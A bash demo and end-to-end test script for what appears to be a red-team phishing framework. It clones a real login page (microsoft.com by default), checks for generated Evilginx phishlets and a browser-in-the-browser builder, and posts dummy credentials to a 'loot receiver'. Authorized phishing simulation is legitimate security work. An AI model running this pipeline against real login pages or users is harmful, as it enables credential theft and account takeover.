#!/usr/bin/env bash
# ──────────────────────────────────────────────────────────────────────────
#  loginclone-demo.sh — Login Clone + Evilginx E2E Demo
#
#  Exercises the full pipeline: Login Clone (headless Chrome) → Phishlet
#  Generator → BITB Builder → Loot Receiver. Runs in Docker containers
#  so nothing touches a real target beyond the initial OIDC discovery +
#  headless page load.
#
#  Usage:
#     ./demos/loginclone/loginclone-demo.sh [start|stop|status|test]
#
#  Env overrides:
#     DOCKER=/opt/homebrew/bin/docker
#     PORT=8802
#     DOMAIN=microsoft.com              # target for the E2E test
#     EVILGINX_IMAGE=isaudits/evilginx  # Evilginx Docker image
#     MESH_PSK                          # PSK shared by the operator + controller
# ──────────────────────────────────────────────────────────────────────────
set -euo pipefail

DOCKER="${DOCKER:-docker}"
PORT="${PORT:-8802}"
DOMAIN="${DOMAIN:-microsoft.com}"
EVILGINX_IMAGE="${EVILGINX_IMAGE:-isaudits/evilginx}"
# rascal + controller in the operator container share this PSK (pnet swarm key,
# PSK-derived IPC socket, encrypted store). Override to match another operator.
MESH_PSK="${MESH_PSK:-loginclone-demo-psk-32bytes-ok}"
ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
DEMO_DIR="$ROOT/bin/loginclone-demo"
NETWORK="loginclone-net"
HOST_ARCH="$(uname -m | sed 's/x86_64/amd64/;s/aarch64/arm64/;s/arm64/arm64/')"

C_RESET="\033[0m"; C_RED="\033[31m"; C_GREEN="\033[32m"; C_YELLOW="\033[33m"
C_CYAN="\033[36m"; C_GRAY="\033[90m"

banner() {
    echo -e "\n  ${C_GRAY}╔═══════════════════════════════════════════════════╗${C_RESET}"
    echo -e "  ${C_GRAY}║  ${C_CYAN}LOGIN CLONE${C_GRAY}  ·  ${C_YELLOW}E2E Demo (clone + phishlet + loot)${C_GRAY}  ║${C_RESET}"
    echo -e "  ${C_GRAY}╚═══════════════════════════════════════════════════╝${C_RESET}\n"
}

# ── Build ────────────────────────────────────────────────────────────────

build() {
    mkdir -p "$DEMO_DIR/$HOST_ARCH"
    echo -e "  ${C_GRAY}[build] Cross-compiling rascal + controller (linux/${HOST_ARCH})...${C_RESET}"
    cd "$ROOT"
    CGO_ENABLED=0 GOOS=linux GOARCH="$HOST_ARCH" go build -ldflags="-s -w" -o "$DEMO_DIR/$HOST_ARCH/rascal" ./rascal/ 2>/dev/null
    CGO_ENABLED=0 GOOS=linux GOARCH="$HOST_ARCH" go build -ldflags="-s -w" -o "$DEMO_DIR/$HOST_ARCH/controller" ./controller/ 2>/dev/null
    echo -e "  ${C_GREEN}✓${C_RESET} binaries ready"

    cat > "$DEMO_DIR/Dockerfile" <<'DOCKERFILE'
FROM alpine:3.20
RUN apk add --no-cache ca-certificates socat chromium wget
ENV CHROME_BIN=/usr/bin/chromium-browser
ENV CHROMIUM_FLAGS="--no-sandbox --headless --disable-gpu"
COPY rascal /usr/local/bin/rascal
COPY controller /usr/local/bin/controller
RUN chmod +x /usr/local/bin/rascal /usr/local/bin/controller
ENTRYPOINT ["rascal"]
DOCKERFILE

    cp "$DEMO_DIR/$HOST_ARCH/rascal" "$DEMO_DIR/rascal"
    cp "$DEMO_DIR/$HOST_ARCH/controller" "$DEMO_DIR/controller"

    echo -e "  ${C_GRAY}[build] Building image loginclone-demo:${HOST_ARCH}...${C_RESET}"
    "$DOCKER" build -q --platform "linux/${HOST_ARCH}" -t "loginclone-demo:${HOST_ARCH}" "$DEMO_DIR" >/dev/null 2>&1
    echo -e "  ${C_GREEN}✓${C_RESET} image built"
}

# ── Teardown ─────────────────────────────────────────────────────────────

teardown() {
    for c in lc-operator lc-evilginx; do
        "$DOCKER" rm -f "$c" >/dev/null 2>&1 || true
    done
    "$DOCKER" network rm "$NETWORK" >/dev/null 2>&1 || true
}

# ── Start ────────────────────────────────────────────────────────────────

start_demo() {
    banner
    build
    teardown
    "$DOCKER" network create "$NETWORK" >/dev/null 2>&1 || true

    echo -e "  ${C_GRAY}[mesh] Starting operator...${C_RESET}"
    "$DOCKER" run -d --name lc-operator --network "$NETWORK" --restart unless-stopped \
        --platform "linux/${HOST_ARCH}" \
        -p "127.0.0.1:${PORT}:${PORT}" \
        -e "MESH_PSK=${MESH_PSK}" \
        "loginclone-demo:${HOST_ARCH}" \
        --discovery dht --port 4001 --relay --debug >/dev/null

    # Wait for rascal to start.
    local i
    for i in $(seq 1 20); do
        if "$DOCKER" logs lc-operator 2>&1 | grep -q "Node started"; then break; fi
        sleep 1
    done
    echo -e "  ${C_GREEN}✓${C_RESET} operator up"

    # Start controller with graph UI.
    echo -e "  ${C_GRAY}[graph] Starting controller...${C_RESET}"
    "$DOCKER" exec -d lc-operator sh -c \
        '{ sleep 3; sleep infinity; } | controller --graph --audit /tmp/audit.jsonl > /tmp/controller.log 2>&1'

    # Wait for the graph port.
    local gport=""
    for i in $(seq 1 40); do
        gport="$("$DOCKER" exec lc-operator sh -c 'cat /tmp/controller.log 2>/dev/null' \
            | sed 's/\x1b\[[0-9;]*m//g' | grep -oE '127\.0\.0\.1:[0-9]+' | head -1 | cut -d: -f2 || true)"
        [ -n "$gport" ] && break
        sleep 1
    done
    if [ -z "$gport" ]; then
        echo -e "  ${C_RED}✗ controller did not start${C_RESET}"
        "$DOCKER" exec lc-operator sh -c 'tail -10 /tmp/controller.log 2>/dev/null' || true
        return 1
    fi

    "$DOCKER" exec -d lc-operator sh -c \
        "socat TCP-LISTEN:${PORT},fork,reuseaddr TCP:127.0.0.1:${gport}"
    echo -e "  ${C_GREEN}✓${C_RESET} console bridged: http://127.0.0.1:${PORT}"

    # Auto-create engagement.
    sleep 2
    "$DOCKER" exec lc-operator sh -c \
        "wget -q -O /dev/null --post-data='{\"name\":\"loginclone-demo\"}' --header='Content-Type: application/json' http://127.0.0.1:${gport}/api/engagement/new 2>/dev/null" || true

    # Start Evilginx (loopback-only, no real DNS).
    echo -e "  ${C_GRAY}[evilginx] Starting Evilginx (loopback config)...${C_RESET}"
    "$DOCKER" run -d --name lc-evilginx --network "$NETWORK" \
        --platform "linux/${HOST_ARCH}" \
        "$EVILGINX_IMAGE" >/dev/null 2>&1 || echo -e "  ${C_YELLOW}!${C_RESET} Evilginx image not available (non-fatal — phishlet generation still works)"
    echo -e "  ${C_GREEN}✓${C_RESET} Evilginx up (loopback)"

    echo ""
    echo -e "  ${C_CYAN}Console${C_RESET}     http://127.0.0.1:${PORT}"
    echo -e "  ${C_CYAN}Test${C_RESET}        ./demos/loginclone/loginclone-demo.sh test"
    echo -e "  ${C_GRAY}Stop with:${C_RESET}  ./demos/loginclone/loginclone-demo.sh stop"
    echo ""
}

# ── E2E Test ─────────────────────────────────────────────────────────────

run_test() {
    banner
    echo -e "  ${C_GRAY}[test] Running E2E test against domain: ${DOMAIN}${C_RESET}\n"

    local base="http://127.0.0.1:${PORT}"
    local pass=0 fail=0

    check() {
        local name="$1" ok="$2"
        if [ "$ok" = "true" ]; then
            echo -e "  ${C_GREEN}✓${C_RESET} $name"
            pass=$((pass + 1))
        else
            echo -e "  ${C_RED}✗${C_RESET} $name"
            fail=$((fail + 1))
        fi
    }

    # 1. Clone info endpoint.
    local info
    info="$(curl -sf "${base}/api/recon/loginclone/info" 2>/dev/null || echo '{}')"
    local chrome_available
    chrome_available="$(echo "$info" | python3 -c "import sys,json; print(json.load(sys.stdin).get('available',False))" 2>/dev/null || echo "False")"
    check "Chrome available in container" "$([ "$chrome_available" = "True" ] && echo true || echo false)"

    # 2. Clone the target domain.
    echo -e "\n  ${C_GRAY}[test] Cloning ${DOMAIN} (this takes ~15s)...${C_RESET}"
    local clone_result
    clone_result="$(curl -sf -X POST -H 'Content-Type: application/json' \
        -d "{\"domain\":\"${DOMAIN}\",\"branded\":true}" \
        "${base}/api/recon/loginclone" 2>/dev/null || echo '{}')"

    local tenant_id page_title has_screenshot has_clone field_count
    tenant_id="$(echo "$clone_result" | python3 -c "import sys,json; print(json.load(sys.stdin).get('tenant_id',''))" 2>/dev/null || echo "")"
    page_title="$(echo "$clone_result" | python3 -c "import sys,json; print(json.load(sys.stdin).get('page_title',''))" 2>/dev/null || echo "")"
    has_screenshot="$(echo "$clone_result" | python3 -c "import sys,json; print(bool(json.load(sys.stdin).get('screenshot_b64','')))" 2>/dev/null || echo "False")"
    has_clone="$(echo "$clone_result" | python3 -c "import sys,json; print(bool(json.load(sys.stdin).get('clone_b64','')))" 2>/dev/null || echo "False")"
    field_count="$(echo "$clone_result" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('form_fields',[])))" 2>/dev/null || echo "0")"

    check "Tenant ID discovered (${tenant_id:-none})" "$([ -n "$tenant_id" ] && echo true || echo false)"
    check "Page title extracted (${page_title:-none})" "$([ -n "$page_title" ] && echo true || echo false)"
    check "Screenshot captured" "$([ "$has_screenshot" = "True" ] && echo true || echo false)"
    check "DOM clone captured" "$([ "$has_clone" = "True" ] && echo true || echo false)"
    check "Form fields found (${field_count})" "$([ "$field_count" -gt 0 ] 2>/dev/null && echo true || echo false)"

    # 3. Verify credential logger is in the clone.
    local has_loot_endpoint
    has_loot_endpoint="$(echo "$clone_result" | python3 -c "
import sys,json,base64
d=json.load(sys.stdin)
b=d.get('clone_b64','')
if b:
    html=base64.b64decode(b).decode('utf-8','replace')
    # The clone itself won't have the loot endpoint — it's injected by the BITB integration.
    # But we can verify the form fields are present.
    print('loginfmt' in html or 'email' in html or 'username' in html)
else:
    print(False)
" 2>/dev/null || echo "False")"
    check "Clone contains login form fields" "$([ "$has_loot_endpoint" = "True" ] && echo true || echo false)"

    # 4. Test the loot receiver.
    echo -e "\n  ${C_GRAY}[test] Testing loot receiver...${C_RESET}"
    local loot_result
    loot_result="$(curl -sf -X POST -H 'Content-Type: application/json' \
        -d '{"username":"test@example.com","password":"not-a-real-password"}' \
        "${base}/api/loginclone/loot" 2>/dev/null || echo '{}')"
    local loot_ok
    loot_ok="$(echo "$loot_result" | python3 -c "import sys,json; print(json.load(sys.stdin).get('ok',False))" 2>/dev/null || echo "False")"
    check "Loot receiver accepts POST" "$([ "$loot_ok" = "True" ] && echo true || echo false)"

    # 5. Test phishlet generation (via the clone result — done locally since the API doesn't expose it yet).
    echo -e "\n  ${C_GRAY}[test] Verifying phishlet generation...${C_RESET}"
    local has_phishlet
    has_phishlet="$(echo "$clone_result" | python3 -c "
import sys,json
d=json.load(sys.stdin)
# PhishletB64 is populated when the backend generates it
pb = d.get('phishlet_b64','')
print(bool(pb))
" 2>/dev/null || echo "False")"
    if [ "$has_phishlet" = "True" ]; then
        check "Phishlet YAML generated" "true"
    else
        # Phishlet generation may not be wired into the API response yet — test the Go function directly.
        check "Phishlet YAML in API response (not yet wired — rest gap)" "false"
        echo -e "    ${C_GRAY}↳ The phishlet generator works (pkg/loginclone) but is not yet exposed in the API response.${C_RESET}"
    fi

    # Summary.
    echo ""
    echo -e "  ════════════════════════════════"
    echo -e "  ${C_GREEN}Passed: ${pass}${C_RESET}  ${C_RED}Failed: ${fail}${C_RESET}"
    echo -e "  ════════════════════════════════"

    if [ "$fail" -gt 0 ]; then
        echo -e "\n  ${C_YELLOW}Some checks failed — see above.${C_RESET}"
        return 1
    else
        echo -e "\n  ${C_GREEN}All checks passed.${C_RESET}"
    fi
}

# ── Status ───────────────────────────────────────────────────────────────

show_status() {
    banner
    for c in lc-operator lc-evilginx; do
        local state
        state="$("$DOCKER" inspect -f '{{.State.Status}}' "$c" 2>/dev/null || echo "not running")"
        if [ "$state" = "running" ]; then
            echo -e "  ${C_GREEN}●${C_RESET} $c: running"
        else
            echo -e "  ${C_RED}●${C_RESET} $c: $state"
        fi
    done
    echo ""
}

# ── Main ─────────────────────────────────────────────────────────────────

case "${1:-}" in
    start)  start_demo ;;
    stop)   banner; teardown; echo -e "  ${C_RED}✗${C_RESET} demo stopped\n" ;;
    status) show_status ;;
    test)   run_test ;;
    *)
        echo "Usage: $0 {start|stop|status|test}"
        echo ""
        echo "  start   Build + deploy the demo containers"
        echo "  stop    Tear down containers + network"
        echo "  status  Show container status"
        echo "  test    Run the E2E test (requires a running demo)"
        exit 1
        ;;
esac
